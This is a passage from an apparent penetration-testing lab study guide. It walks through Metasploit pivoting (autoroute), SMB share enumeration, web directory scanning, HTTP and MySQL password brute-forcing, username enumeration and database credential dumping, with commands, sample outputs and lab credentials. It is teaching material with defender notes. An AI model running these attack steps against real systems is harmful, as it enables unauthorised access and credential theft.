          RX packets:10081 errors:0 dropped:0 overruns:0 frame:0
          TX packets:10051 errors:0 dropped:0 overruns:0 carrier:0
          collisions:0 txqueuelen:0
          RX bytes:829119 (829.1 KB)  TX bytes:550251 (550.2 KB)

eth1      Link encap:Ethernet  HWaddr 02:42:c0:71:7c:02
          inet addr:192.113.124.2  Bcast:192.113.124.255  Mask:255.255.255.0
          UP BROADCAST RUNNING MULTICAST  MTU:1500  Metric:1
          RX packets:18 errors:0 dropped:0 overruns:0 frame:0
          TX packets:0 errors:0 dropped:0 overruns:0 carrier:0
          collisions:0 txqueuelen:0
          RX bytes:1532 (1.5 KB)  TX bytes:0 (0.0 B)
```

How to read it:

- `eth0` has `192.86.140.3`. That is the address you reached from outside.
- `eth1` has `192.113.124.2`. That is the second network. You cannot reach
  it directly.
- `RX packets:18` and `TX packets:0` on eth1 means almost nothing has used
  that interface. It is a quiet internal link.
- The `02:42:` MAC prefix is the Docker convention. These are containers,
  which is why the interfaces look like this.

Then add the route:

```text
meterpreter > run autoroute -s 192.113.124.2
```

Sample output:

```text
[!] Meterpreter scripts are deprecated. Try post/multi/manage/autoroute
[!] Example: run post/multi/manage/autoroute OPTION=value [...]

[*] Adding a route to 192.113.124.2/255.255.255.0...

[+] Added route to 192.113.124.2/255.255.255.0 via 192.86.140.3

[*] Use the -p option to list all active routes
```

How to read it:

- The two `[!]` lines are deprecation warnings. `run autoroute` still works,
  but the supported form is `post/multi/manage/autoroute`. Use the new form
  in new work.
- `Adding a route to 192.113.124.2/255.255.255.0` shows the subnet and mask
  MSF derived. You passed the victim's own address and MSF applied its
  netmask to get the range.
- `Added route ... via 192.86.140.3` names the gateway. The gateway is the
  session's own address on the first network.
- `Use the -p option` is the hint for listing routes. `run autoroute -p`
  prints them.

Then scan:

```text
msf5 auxiliary(scanner/portscan/tcp) > run
```

Sample output:

```text
[+] 192.113.124.3: - 192.113.124.3:22 - TCP OPEN
[+] 192.113.124.3: - 192.113.124.3:21 - TCP OPEN
[+] 192.113.124.3: - 192.113.124.3:80 - TCP OPEN
```

How to read it:

- The host is `192.113.124.3`, the next address after the victim's
  `192.113.124.2`.
- Three ports: 22 SSH, 21 FTP, 80 HTTP. That is a full enumeration target
  in one line each.
- The scan worked because the route exists. Without `autoroute` the same
  module would time out.

**Useful variations:**

- Modern form: `use post/multi/manage/autoroute` then `set SUBNET
  192.113.124.0` and `run`.
- List routes: `run autoroute -p` or `route print`.
- Remove a route: `route remove 192.113.124.0/24`.
- Scan a whole subnet: `set RHOSTS 192.113.124.0/24` in the port scanner.

**Common mistakes and fixes:**

- Passing the network address instead of the victim's address to the old
  `autoroute -s`. Fix: the old script expects the victim's interface
  address and derives the subnet from the mask. The modern post module
  expects the subnet.
- Forgetting that the route lives with the session. Fix: if the session
  dies, the route dies. Re-establish both.
- Running nmap instead of an MSF module after adding the route. Fix: nmap
  does not read MSF's routing table. Use an auxiliary module, `connect`, or
  a SOCKS proxy with proxychains.

**Worked example.** You have a shell as `www-data` on 192.86.140.3. You run
`ifconfig` and spot eth1 on 192.113.124.2. You run `run autoroute -s
192.113.124.2`, then `use auxiliary/scanner/portscan/tcp`, set `RHOSTS
192.113.124.3`, and run. Three ports come back. You have just reached a
network that has no route from your machine.

**Lab question angle:** "What does `autoroute` do?" Answer: it adds a route
to a subnet through an existing session, so MSF modules can reach hosts on
that subnet. "Why can you not use nmap after adding the route?" Answer:
nmap does not read MSF's routing table. Use an MSF module or a SOCKS proxy.

**Why it works and how defenders stop it:** the second network trusts the
first host, so traffic from it is allowed. Defenders stop this with
internal segmentation, host firewalls that limit outbound connections, and
monitoring for a server that suddenly starts scanning its own subnet.

**Memory aid:** `autoroute` signs the corridor, the scanner walks it.

### 3.19 SMB Share Enumeration with smb_enumshares

**In one line:** `smb_enumshares` lists every share on an SMB server and,
with `ShowFiles` on, the files inside them.

**Theory in simple words.** SMB is the file sharing protocol on port 445,
and on older systems also port 139. A share is a named folder that the
server publishes. Some shares are administrative, like `IPC$` and `C$`.
Some are real data, often named after the user whose home directory they
expose.

The module on page 14 is `auxiliary/scanner/smb/smb_enumshares`. Its
options table shows the standard SMB credential fields plus three that are
specific to this module: `LogSpider`, `MaxDepth`, and `ShowFiles`.

Analogy: walking up to a building and reading every name plate by the door.
You are not opening the doors yet. You are writing down which ones have
names and which names look interesting.

**How it works:**

1. You set `RHOSTS` to the target.
2. You optionally set `SMBUser` and `SMBPass`. Without them the module tries
   a null session.
3. `ShowFiles true` makes the module list files inside each share, not just
   the share names.
4. `MaxDepth` limits how deep it recurses.
5. `SpiderShares` turns on recursive crawling. It is slow, so leave it off
   until you know which share matters.
6. The module prints one `[+]` line per share.

**Hands-on: enumerate shares and their files.**

```text
msf5 auxiliary(scanner/smb/smb_enumshares) > show options
```

The options table from the capture:

| Option | Setting | Req | What it does |
|---|---|---|---|
| LogSpider | 3 | no | 0 off, 1 CSV, 2 table, 3 one liner |
| MaxDepth | 999 | yes | Max subdirectories to spider |
| RHOSTS | 192.91.46.3 | yes | Target range or CIDR |
| SMBDomain | (blank) | no | Windows domain for auth |
| SMBPass | (blank) | no | Password for the username |
| SMBUser | (blank) | no | Username to authenticate as |
| ShowFiles | false | yes | Show files when spidering |
| SpiderProfiles | true | no | Spider profiles when share is C$ |
| SpiderShares | false | no | Spider shares recursively |
| THREADS | 1 | yes | Concurrent threads |

Then turn on file listing and run:

```text
msf5 auxiliary(scanner/smb/smb_enumshares) > set ShowFiles true
ShowFiles => true

msf5 auxiliary(scanner/smb/smb_enumshares) > run
```

Sample output:

```text
[+] 192.91.46.3:139 - public - (DS)
[+] 192.91.46.3:139 - john - (DS)
[+] 192.91.46.3:139 - aisha - (DS)
[+] 192.91.46.3:139 - emma - (DS)
[+] 192.91.46.3:139 - everyone - (DS)
[+] 192.91.46.3:139 - IPC$ - (I) IPC Service (samba.recon.lab)
[*] 192.91.46.3: - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

How to read it:

- Every line shows port 139, which means the server is talking SMB over
  NetBIOS. Port 445 may also be open; this module reported the session it
  used.
- `public`, `john`, `aisha`, `emma`, and `everyone` are disk shares. The
  `(DS)` marker means disk share. That marker is added context; the notes
  show it but do not define it.
- `IPC$` with `(I)` is the inter-process communication share. It carries no
  files. It is used for named pipes and it is the share that makes a null
  session useful.
- `samba.recon.lab` is the server's NetBIOS name. That is your hostname
  answer if a question asks for it.
- Shares named after people are home directories. They usually contain
  documents, SSH keys, and backups.

**Useful variations:**

- `set SMBUser john` and `set SMBPass Password123` to enumerate as a user.
  More shares appear when you authenticate.
- `set SpiderShares true` to crawl inside each share. Slow but thorough.
- `set MaxDepth 2` to keep the crawl shallow.
- `set THREADS 10` to speed up a multi-host scan.

**Common mistakes and fixes:**

- Leaving `ShowFiles` at `false` and concluding the shares are empty. Fix:
  the module lists share names by default, not files.
- Running with no credentials and seeing only `IPC$`. Fix: that is a
  restricted server. Try a guest account or a found credential.
- Confusing `IPC$` with a data share. Fix: `IPC$` is for pipes. Look at the
  disk shares.

**Worked example.** You run the module with `ShowFiles true` against
192.91.46.3 and get six shares. You see `john`, `aisha`, and `emma`, which
are user home directories, and `public`, which is usually world readable.
You try `smbclient //192.91.46.3/public -N` and get a listing without a
password. That is the null session path, and the share names told you where
to try it.

**Lab question angle:** "Which option makes `smb_enumshares` list files as
well as shares?" Answer: `ShowFiles`. "What is `IPC$`?" Answer: the
inter-process communication share, used for named pipes, not for files.

**Why it works and how defenders stop it:** SMB answers share listings
before authentication on many configurations, because the protocol was
designed for convenience on a trusted LAN. Defenders disable null sessions,
require signing, restrict share permissions, and remove shares named after
users.

**Memory aid:** `ShowFiles true` turns a name plate into a window.

### 3.20 HTTP Header, Directory, and File Scanners

**In one line:** three auxiliary modules cover a web server: one reads the
headers, one guesses directories, and one guesses file names.

**Theory in simple words.** Page 14 shows three HTTP auxiliary modules in a
row. They do different jobs and you run them in a sensible order.

- `auxiliary/scanner/http/http_header` reads the response headers and
  reports what the server admits to.
- `auxiliary/scanner/http/dir_scanner` requests a list of directory names
  and reports the ones that exist.
- `auxiliary/scanner/http/files_dir` requests a list of file names and
  reports the ones that exist.

Analogy: you are looking at a building. `http_header` reads the sign above
the door. `dir_scanner` tries every door name on a list. `files_dir` tries
every window name on a list.

**How it works:**

1. `http_header` sends one request and parses the response headers.
2. `dir_scanner` reads a wordlist, appends each word to the base path, and
   checks the status code.
3. `files_dir` does the same with file names and can append an extension.
4. Both scanners use a default dictionary from the MSF data directory.
5. Both report only the paths that returned something other than a 404.

**Hands-on: read the headers first.**

```text
msf5 auxiliary(scanner/http/http_header) > run
```

Sample output:

```text
[+] 192.140.160.3:80 : CONTENT-TYPE: text/html
[+] 192.140.160.3:80 : LAST-MODIFIED: Wed, 27 Feb 2019 04:21:01 GMT
[+] 192.140.160.3:80 : SERVER: Apache/2.4.18 (Ubuntu)
[+] 192.140.160.3:80 : detected 3 headers

[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

How to read it:

- `SERVER: Apache/2.4.18 (Ubuntu)` is the version. Apache 2.4.18 is old and
  has several known issues. This one line is the most valuable output of
  the three modules.
- `LAST-MODIFIED: Wed, 27 Feb 2019` tells you the content has not changed
  since 2019. An unmaintained site is a soft target.
- `detected 3 headers` is a count, not a limit. The module reports the
  headers it considers interesting.
- No `X-Powered-By` header means PHP or another runtime is not advertising
  itself. That is a small hardening win for the defender.

Then the directory scanner options:

```text
msf5 auxiliary(scanner/http/dir_scanner) > show options
```

| Option | Setting | Req | What it does |
|---|---|---|---|
| DICTIONARY | `wmap_dirs.txt` | no | Wordlist path |
| PATH | / | yes | Base path to scan |
| Proxies | (blank) | no | Proxy chain |
| RHOSTS | 192.140.160.3 | yes | Target range |
| RPORT | 80 | yes | Target port |
| SSL | false | no | Use TLS |
| THREADS | 1 | yes | Concurrent threads |
| VHOST | (blank) | no | HTTP virtual host |

The full dictionary path is
`/usr/share/metasploit-framework/data/wmap/wmap_dirs.txt`.

And the file scanner options:

```text
msf5 auxiliary(scanner/http/files_dir) > show options
```

| Option | Setting | Req | What it does |
|---|---|---|---|
| DICTIONARY | `wmap_files.txt` | no | Wordlist path |
| EXT | (blank) | no | Extension to append |
| PATH | / | yes | Base path to scan |
| Proxies | (blank) | no | Proxy chain |
| RHOSTS | 192.140.160.3 | yes | Target range |
| RPORT | 80 | yes | Target port |
| SSL | false | no | Use TLS |
| THREADS | 1 | yes | Concurrent threads |
| VHOST | (blank) | no | HTTP virtual host |

The full dictionary path is
`/usr/share/metasploit-framework/data/wmap/wmap_files.txt`.

How to read the two tables:

- `DICTIONARY` is the wordlist. `wmap_dirs.txt` for directories,
  `wmap_files.txt` for files. Both ship with MSF.
- `PATH /` is the base path. Change it to `/admin/` to scan under a
  subdirectory.
- `EXT` only exists in `files_dir`. Set it to `php` to try `index.php`,
  `config.php`, and so on.
- `VHOST` is for virtual hosting. Set it when one IP serves several sites.
- `THREADS 1` is slow. Raise it to 10 or 20 in a lab.

**Useful variations:**

- `set DICTIONARY /usr/share/wordlists/dirb/common.txt` to use a different
  list.
- `set PATH /admin/` to scan a subdirectory.
- `set EXT php` in `files_dir` to append an extension.
- `set SSL true` and `set RPORT 443` for HTTPS.

**Common mistakes and fixes:**

- Running `dir_scanner` against a site that returns 200 for everything.
  Fix: check a random path first. If it returns 200, the site has a custom
  404 and the results are noise.
- Forgetting `PATH`. Fix: the default is `/`, which is right for a first
  pass but wrong for a subdirectory.
- Using `files_dir` without `EXT` on a PHP site. Fix: set `EXT php`, or you
  will miss every page.

**Worked example.** You run `http_header` and see Apache 2.4.18 on Ubuntu.
You run `dir_scanner` and find `/secure/` and `/icons/`. You run
`files_dir` with `EXT php` and find `index.php` and `config.php`. Now you
have a login page and a config file. The next block uses the login page.

**Lab question angle:** "Which module reads server headers?" Answer:
`auxiliary/scanner/http/http_header`. "Which option appends a file
extension in `files_dir`?" Answer: `EXT`.

**Why it works and how defenders stop it:** the scanners rely on the server
answering differently for a real path than for a missing one. Defenders
return a consistent 404, rate-limit repeated requests, and remove version
headers. None of that stops a determined scan, but all of it slows it down
and makes it visible.

**Memory aid:** Header reads the sign, dir finds the doors, files finds the
windows.

### 3.21 HTTP Login Brute Force with http_login

**In one line:** `http_login` tries a username and password list against a
web login form and tells you which pair worked.

**Theory in simple words.** A login form is an authentication check over
HTTP. If the server has no lockout and no rate limit, you can try a list of
passwords as fast as the server answers. `http_login` does that for HTTP
Basic and Digest authentication and for form-based logins that use the
standard `Authorization` header.

The capture on page 15 shows the options table and one `set` command. It
does not show a run, so the result is not reproduced here.

Analogy: trying every key on a keyring in a door. Slow, noisy, and it only
works if nobody is watching the door and the lock never jams.

**How it works:**

1. You set `RHOSTS` and `RPORT`.
2. You set `AUTH_URI` to the path that triggers the login, for example
   `/secure/`.
3. You set `USER_FILE` and `PASS_FILE`, or `USERPASS_FILE` for pairs.
4. You set `STOP_ON_SUCCESS true` so the module stops at the first hit.
5. The module sends one request per pair and reads the status code.
6. A 200 or a redirect where a 401 was expected means the pair worked.

**Hands-on: read the options and set the login path.**

```text
msf5 auxiliary(scanner/http/http_login) > show options
```

The capture lists 18 options. The ones you act on:

| Option | Setting | Req | What it does |
|---|---|---|---|
| AUTH_URI | (blank) | no | URI to authenticate against |
| BLANK_PASSWORDS | false | no | Try blank passwords |
| BRUTEFORCE_SPEED | 5 | yes | Speed, 0 to 5 |
| DB_ALL_CREDS | false | no | Try stored user/pass pairs |
| DB_ALL_PASS | false | no | Add stored passwords |
| DB_ALL_USERS | false | no | Add stored users |
| PASS_FILE | default list | no | Password wordlist |
| Proxies | (blank) | no | Proxy chain |
| REQUESTTYPE | GET | no | GET, PUT, or PROPFIND |
| RHOSTS | 192.140.160.3 | yes | Target range |
| RPORT | 80 | yes | Target port |
| SSL | false | no | Use TLS |
| STOP_ON_SUCCESS | false | yes | Stop on first hit |
| THREADS | 1 | yes | Concurrent threads |
| USERPASS_FILE | default list | no | User and pass pairs |
| USER_AS_PASS | false | no | Try user as password |
| USER_FILE | default list | no | Username wordlist |
| VERBOSE | true | yes | Print every attempt |
| VHOST | (blank) | no | Virtual host |

The three default wordlists, exactly as printed:

```text
/usr/share/metasploit-framework/data/wordlists/http_default_pass.txt
/usr/share/metasploit-framework/data/wordlists/http_default_userpass.txt
/usr/share/metasploit-framework/data/wordlists/http_default_users.txt
```

Then set the login path:

```text
msf5 auxiliary(scanner/http/http_login) > set AUTH_URI /secure/
AUTH_URI => /secure/
```

How to read it:

- `AUTH_URI /secure/` is the path that returns the 401. You found it with
  `dir_scanner` in block 3.20.
- `STOP_ON_SUCCESS` defaults to `false`, which means the module keeps
  guessing after it wins. Set it to `true` in a lab.
- `BRUTEFORCE_SPEED 5` is the fastest setting. Lower it if the server starts
  returning errors.
- `VERBOSE true` prints every attempt. That is useful once and noisy after
  that. Set it to `false` for a long list.
- `USER_AS_PASS` is worth turning on. People reuse their username as their
  password more often than you would expect.

**Useful variations:**

- `set USER_FILE` to
  `/usr/share/metasploit-framework/data/wordlists/common_users.txt`
  for a short user list.
- `set PASS_FILE /usr/share/wordlists/rockyou.txt` for a real password
  list.
- `set STOP_ON_SUCCESS true` before every run.
- `set THREADS 10` to speed up, if the server tolerates it.

**Common mistakes and fixes:**

- Setting `AUTH_URI` to `/` when the login is at `/secure/`. Fix: the URI
  must be the protected path, not the site root.
- Leaving `STOP_ON_SUCCESS` at `false`. Fix: set it to `true`, or the module
  keeps hammering a door that is already open.
- Expecting a hit when the server uses a form with a CSRF token. Fix:
  `http_login` handles header authentication. For a token-based form, use
  Burp Intruder or a tool that keeps the session.

**Worked example.** You run `dir_scanner` and find `/secure/`. You request
it and get a 401. You load `http_login`, set `AUTH_URI /secure/`, set
`STOP_ON_SUCCESS true`, and run with the default lists. The module reports
one working pair. You now have a credential for the web application, and
the same pair is worth trying on SSH and SMB.

**Lab question angle:** "Which option tells `http_login` where the login
lives?" Answer: `AUTH_URI`. "Why set `STOP_ON_SUCCESS`?" Answer: so the
module stops guessing once a credential works, which reduces noise and
lockout risk.

**Why it works and how defenders stop it:** the server answers every
attempt, so the attacker gets unlimited guesses. Defenders add account
lockout, rate limiting, CAPTCHA, multi-factor authentication, and
monitoring for many 401 responses from one address.

**Memory aid:** `AUTH_URI` points at the door, `STOP_ON_SUCCESS` stops at
the first key that turns.

### 3.22 Apache UserDir Enumeration and Searching Modules

**In one line:** `apache_userdir_enum` finds real Linux accounts by
requesting `/~username`, and `search` finds the module you need when you
only know a keyword.

**Theory in simple words.** Apache's `mod_userdir` publishes a per-user
directory at `/~username`. If the module is enabled, a request for an
existing user returns something other than 404. That turns a web server
into a username oracle.

The capture on page 15 shows the module run and then a `search http_login`.
Both are worth reading closely.

Analogy: a hotel switchboard that says "no such guest" for a fake name and
"connecting" for a real one. You learn the guest list without ever entering
a room.

**How it works:**

1. You set `USER_FILE` to a list of candidate usernames.
2. The module requests `http://host/~name` for each one.
3. A 404 means the user does not exist, or the module is off.
4. A 200 or a 403 means the user exists.
5. The module prints `[+]` for a hit and `[*]` for a miss.
6. At the end it prints a summary line with every user it found.

**Hands-on: enumerate users, then search for a module.**

```text
msf5 auxiliary(scanner/http/apache_userdir_enum) > set USER_FILE
/usr/share/metasploit-framework/data/wordlists/common_users.txt
msf5 auxiliary(scanner/http/apache_userdir_enum) > run
```

Sample output:

```text
[*] http://192.140.160.3/~sysadmin - Trying UserDir: 'sysadmin'
[*] http://192.140.160.3/ - Apache UserDir: 'sysadmin' not found
[*] http://192.140.160.3/~rooty - Trying UserDir: 'rooty'
[+] http://192.140.160.3/ - Apache UserDir: 'rooty' found
[*] http://192.140.160.3/~demo - Trying UserDir: 'demo'
[*] http://192.140.160.3/ - Apache UserDir: 'demo' not found
[*] http://192.140.160.3/~auditor - Trying UserDir: 'auditor'
[*] http://192.140.160.3/ - Apache UserDir: 'auditor' not found
[*] http://192.140.160.3/~anon - Trying UserDir: 'anon'
[*] http://192.140.160.3/ - Apache UserDir: 'anon' not found
[*] http://192.140.160.3/~administrator - Trying UserDir: 'administrator'
[*] http://192.140.160.3/ - Apache UserDir: 'administrator' not found
[*] http://192.140.160.3/~diag - Trying UserDir: 'diag'
[*] http://192.140.160.3/ - Apache UserDir: 'diag' not found

[+] http://192.140.160.3/ - Users found: rooty

[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

How to read it:

- Each user gets two lines: one `Trying` and one result. The result line is
  the one that matters.
- `[+] ... 'rooty' found` is the only hit. `rooty` is a real account on the
  server.
- `Users found: rooty` is the summary. If a question asks for a username,
  this is the line to quote.
- The `[+]` marker on the summary line means at least one hit. If every
  attempt missed, the summary would not print a found line at all.

Then search for a login module:

```text
msf5 auxiliary(scanner/http/apache_userdir_enum) > search http_login
```

Sample output, with the long descriptions shortened:

| # | Name | Rank | Check |
|---|---|---|---|
| 1 | `auxiliary/scanner/http/dlink_dir_300_615_http_login` | normal | Yes |
| 2 | `auxiliary/scanner/http/dlink_dir_615h_http_login` | normal | Yes |
| 3 | `auxiliary/scanner/http/dlink_dir_session_cgi_http_login` | normal | Yes |
| 4 | `auxiliary/scanner/http/http_login` | normal | Yes |
| 5 | `auxiliary/scanner/vmware/vmware_http_login` | normal | Yes |

How to read it:

- Row 4 is the generic module from block 3.21. The others are for specific
  D-Link routers and VMware.
- `Rank normal` for all five means none of them is rated excellent. Expect
  some noise.
- `Check Yes` means the module can test without fully running.
- The `#` column is the shortcut. `use 4` loads row 4.
- The capture also prints a `Disclosure Date` column and a description
  column. The descriptions are shortened here to fit the table.

**Useful variations:**

- `set USER_FILE /usr/share/metasploit-framework/data/wordlists/unix_users.txt`
  for a longer list.
- `use 4` to load the fourth search result without typing the path.
- `search apache type:auxiliary` to see every Apache auxiliary module.
- `grep rooty` on the output if you save it to a file.

**Common mistakes and fixes:**

- Running the module when `mod_userdir` is disabled. Fix: every request
  returns 404 and you learn nothing. Check one known user by hand first.
- Confusing a 403 with a miss. Fix: 403 means the directory exists but is
  not readable. That is still a valid username.
- Trusting the list. Fix: `common_users.txt` is short. A real engagement
  needs a list built from the organisation.

**Worked example.** You run the module against 192.140.160.3 and get one
hit: `rooty`. You then run `http_login` with `USER_FILE` set to a file
containing only `rooty` and a password list. One username plus a password
list is a much faster attack than a full user-by-password matrix.

**Lab question angle:** "What does `apache_userdir_enum` find?" Answer:
valid Linux usernames, by requesting `/~username` and comparing responses.
"What does a 403 mean in this scan?" Answer: the user directory exists but
is not readable, so the user is valid.

**Why it works and how defenders stop it:** the server answers differently
for a real user than for a fake one. Defenders disable `mod_userdir`, or
return an identical 404 for both cases, which removes the oracle.

**Memory aid:** `/~name` is the question, 404 is the no, 200 or 403 is the
yes.

### 3.23 MySQL Login Brute Force

**In one line:** `mysql_login` tries username and password pairs against
the MySQL port and reports the pair that authenticates.

**Theory in simple words.** MySQL listens on TCP 3306. If the server allows
remote connections and has no connection limit or lockout, you can guess
credentials directly. `mysql_login` is the auxiliary module that does it.

The capture on page 16 shows three `set` commands and then ends. The run
result is not captured, so it is not reproduced here.

Analogy: knocking on a service door with a list of names. The door answers
"wrong name" or "come in". Nothing else happens until one works.

**How it works:**

1. You set `RHOSTS` and `RPORT 3306`.
2. You set `USERNAME` to one account, or `USER_FILE` to a list.
3. You set `PASS_FILE` to a password list.
4. The module opens a MySQL connection for each pair.
5. A successful authentication returns a `[+]` line with the pair.
6. `VERBOSE false` suppresses the failed attempts.

**Hands-on: set the target account and the wordlist.**

```text
msf5 auxiliary(scanner/mysql/mysql_login) > set USERNAME root
USERNAME => root

msf5 auxiliary(scanner/mysql/mysql_login) > set PASS_FILE
/usr/share/metasploit-framework/data/wordlists/unix_passwords.txt

msf5 auxiliary(scanner/mysql/mysql_login) > set VERBOSE false
```

How to read it:

- `USERNAME root` targets one account. MySQL's `root` is the database
  superuser, so a hit is worth a lot.
- `PASS_FILE` points at the MSF wordlist. The full path is
  `/usr/share/metasploit-framework/data/wordlists/unix_passwords.txt`.
- `VERBOSE false` hides the failures. Without it you get one line per
  attempt, which buries the hit.
- The capture ends on this command line. The `run` and its output are not
  in the notes.

**Useful variations:**

- `set USER_FILE` instead of `USERNAME` to try several accounts.
- `set BLANK_PASSWORDS true` to test for an empty root password, which is a
  classic misconfiguration.
- `set STOP_ON_SUCCESS true` to stop at the first hit.
- `set THREADS 5` to speed up, if the server allows concurrent connections.

**Common mistakes and fixes:**

- Forgetting `RPORT`. Fix: the default is 3306, but if the scan found MySQL
  on another port, set it.
- Running against a server that binds to localhost only. Fix: the connection
  is refused. You need a foothold on the host first.
- Leaving `VERBOSE true` on a long list. Fix: set it to `false`. The hit
  still prints.

**Worked example.** You find 3306 open with MySQL 5.5.61. You set
`USERNAME root`, `PASS_FILE` to the unix list, `VERBOSE false`, and run. The
module prints one `[+]` line with `root` and a password. You then use that
pair in `mysql_enum` and `mysql_schemadump` to read the whole database.

**Lab question angle:** "Which port does `mysql_login` target by default?"
Answer: 3306. "Which option hides failed attempts?" Answer: `VERBOSE
false`.

**Why it works and how defenders stop it:** MySQL answers authentication
attempts without delay by default. Defenders bind it to localhost, use
strong passwords, install `fail2ban`, and restrict 3306 at the firewall.

**Memory aid:** One user, one list, one hit.

### 3.24 MySQL Enumeration with mysql_enum

**In one line:** `mysql_enum` uses a working credential to read the MySQL
version, accounts, privileges, and configuration.

**Theory in simple words.** Once you can log in to MySQL, the database
tells you a great deal about itself. `auxiliary/admin/mysql/mysql_enum`
collects that in one run: version, operating system, accounts, password
hashes, privileges, and the database list.

The capture on page 16 shows the module `info` and two `set` commands. The
`info` output is the best place to learn what the module needs.

Analogy: you have a key to the building. `mysql_enum` is the walk-through
where you read every notice board and every door label.

**How it works:**

1. You set `RHOSTS`, `RPORT`, `USERNAME`, and `PASSWORD`.
2. The module connects and runs a fixed set of queries.
3. It prints the version and the host name.
4. It lists accounts and their password hashes.
5. It lists privileges and databases.
6. It stores what it finds in the database, so `creds` and `loot` show it
   later.

**Hands-on: read the module info, then set credentials.**

```text
msf5 auxiliary(admin/mysql/mysql_enum) > info
```

Sample output:

```text
       Name: MySQL Enumeration Module
     Module: auxiliary/admin/mysql/mysql_enum
    License: Metasploit Framework License (BSD)
       Rank: Normal

Provided by:
  Carlos Perez <carlos_perez@darkoperator.com>

Check supported:
  No

Basic options:
  Name      Current Setting  Required  Description
  ----      ---------------  --------  -----------
  PASSWORD                   no        Password for the username
  RHOSTS    192.143.6.3      yes       Target address range or CIDR
  RPORT     3306             yes       The target port (TCP)
  USERNAME                   no        The username to authenticate as

Description:
  This module allows for simple enumeration of MySQL Database Server
  provided proper credentials to connect remotely.

References:
  CVE: Not available
  https://cisecurity.org/benchmarks.html
```

Then set the credentials:

```text
msf5 auxiliary(admin/mysql/mysql_enum) > set PASSWORD twinkle
PASSWORD => twinkle
msf5 auxiliary(admin/mysql/mysql_enum) > set USERNAME root
USERNAME => root
```

How to read it:

- `Module: auxiliary/admin/mysql/mysql_enum` confirms the type. `admin`
  means it needs credentials and does privileged work, not scanning.
- `Rank: Normal` is the reliability rating.
- `Check supported: No` means there is no safe test. Running it is the test.
- `RHOSTS` is already set to 192.143.6.3 and `RPORT` to 3306, so the target
  is ready.
- `PASSWORD` and `USERNAME` are optional in the table because the module can
  try an anonymous connection. In practice you set both.
- The description states the requirement plainly: proper credentials to
  connect remotely.
- The reference to `cisecurity.org/benchmarks.html` is the CIS MySQL
  benchmark. It is the checklist the module's checks are based on.

**Useful variations:**

- `set PASSWORD` with a blank value to try an empty password.
- `use auxiliary/admin/mysql/mysql_enum` then `run` after the two sets.
- `creds` afterwards to see the accounts the module stored.
- `mysql_sql` for a custom query when the built-in checks are not enough.

**Common mistakes and fixes:**

- Running without credentials. Fix: the module needs a login. Get one from
  `mysql_login` first.
- Expecting a vulnerability report. Fix: `mysql_enum` reports configuration
  and accounts. It does not exploit anything.
- Forgetting that the results go into the database. Fix: run `creds` and
  `loot` after it, or you will miss half the output.

**Worked example.** You have `root:twinkle` from `mysql_login`. You load
`mysql_enum`, set both fields, and run. The module prints the version, the
account list with hashes, and the privilege table. You run `creds` and see
ten accounts stored. That is the credential base for the rest of the
engagement.

**Lab question angle:** "What does `mysql_enum` need before it runs?"
Answer: valid credentials for a remote MySQL account. "Where do its results
go?" Answer: into the MSF database, readable with `creds` and `loot`.

**Why it works and how defenders stop it:** a database account with broad
privileges can read the user table, which holds every password hash.
Defenders apply least privilege, remove anonymous accounts, and audit who
can connect remotely.

**Memory aid:** `mysql_enum` is the walk-through after the key works.

### 3.25 Schema Dump, loot, and creds

**In one line:** `mysql_schemadump` writes the database structure to a loot
file, and `loot` and `creds` are the two commands that show you what every
module stored.

**Theory in simple words.** Three commands share page 17 and they belong
together because they are the payoff of the MySQL work.

- `mysql_schemadump` reads the table definitions and writes them to a file
  under `/root/.msf4/loot/`.
- `loot` lists every file and data item a module has stored.
- `creds` lists every credential a module has found, with its type and the
  John the Ripper format that can crack it.

Analogy: `schemadump` is photocopying the filing cabinet's index.
`loot` is the box of photocopies. `creds` is the list of keys you found
along the way.

**How it works:**

1. `mysql_schemadump` connects with the credentials you set.
2. It queries the schema and writes a text file into the loot directory.
3. `loot` prints one row per stored item with its path.
4. `creds` prints one row per credential with the hash and its format.
5. Both read the current workspace only.
6. `creds -h` and `loot -h` list the filters.

**Hands-on: read the three tables.**

```text
msf5 auxiliary(scanner/mysql/mysql_schemadump) > services
```

Sample output:

```text
Services

host         port   proto  name   state  info
192.143.6.3  3306   tcp    mysql  open   5.5.61-0ubuntu0.14.04.1
```

Then the loot:

```text
msf5 auxiliary(scanner/mysql/mysql_schemadump) > loot
```

The capture prints one row. The path is split here at the directory
boundary because it is longer than a code line:

```text
host: 192.143.6.3   service: mysql   type: mysql_schema
name: 192.143.6.3_mysql_schema.txt   content: text/plain
info: MySQL Schema
path: /root/.msf4/loot/
20211113233527_MySQL_ENUM_192.143.6.3_mysql_schema_403887.txt
```

Then the credentials:

```text
msf5 auxiliary(scanner/mysql/mysql_schemadump) > creds
```

Sample output, condensed to the columns that matter:

| User | Secret | Type |
|---|---|---|
| root | (blank) | Blank password |
| root | `*A0E23B565BACCE3E70D223915ABF2554B2540144` | Hash |
| root | twinkle | Password |
| debian-sys-maint | `*F4E71A0BE028B3688230B992EEAC70BC598FA723` | Hash |
| filetest | `*81F5E21E35407D884A6CD4A731AEBFB6AF209E1B` | Hash |
| ultra | `*94BDCEBE19083CE2A1F959FD02F964C7AF4CFC29` | Hash |
| guest | `*17FD2DDCC01E0E66405FB1BA16F033188D18F646` | Hash |
| gopher | `*027ADC92DD1A83351C64ABCD8BD4BA16EEDA0AB0` | Hash |
| backup | `*E6DEAD2645D88071D28F004A209691AC60A72AC9` | Hash |
| sysadmin | `*78A1258090DAA81738418E11B73EB494596DFDD3` | Hash |

How to read it:

- `services` confirms the version: `5.5.61-0ubuntu0.14.04.1`. That is MySQL
  5.5 on Ubuntu 14.04, both long out of support.
- In `loot`, `type: mysql_schema` is the item type and `content:
  text/plain` is the format. The path tells you where to read it.
- The timestamp `20211113233527` is year, month, day, hour, minute, second.
  It tells you when the module ran.
- In `creds`, the `*` prefix marks a MySQL 4.1+ password hash. The 40 hex
  characters after it are the SHA1 of the password hash.
- `Blank password` for root is a real finding, not a display bug. It means
  one root account has no password.
- `twinkle` appears as a plain `Password` because the module captured it in
  clear text during the login.
- The capture also prints a `JtR format` column with `mysql,mysql-sha1`.
  That is the format string you pass to John.

**Useful variations:**

- `loot -t mysql_schema` shows only schema dumps.
- `creds -p 3306` shows only credentials from port 3306.
- `creds -o /root/creds.csv` exports the table.
- `cat` the loot file from the shell to read the schema.

**Common mistakes and fixes:**
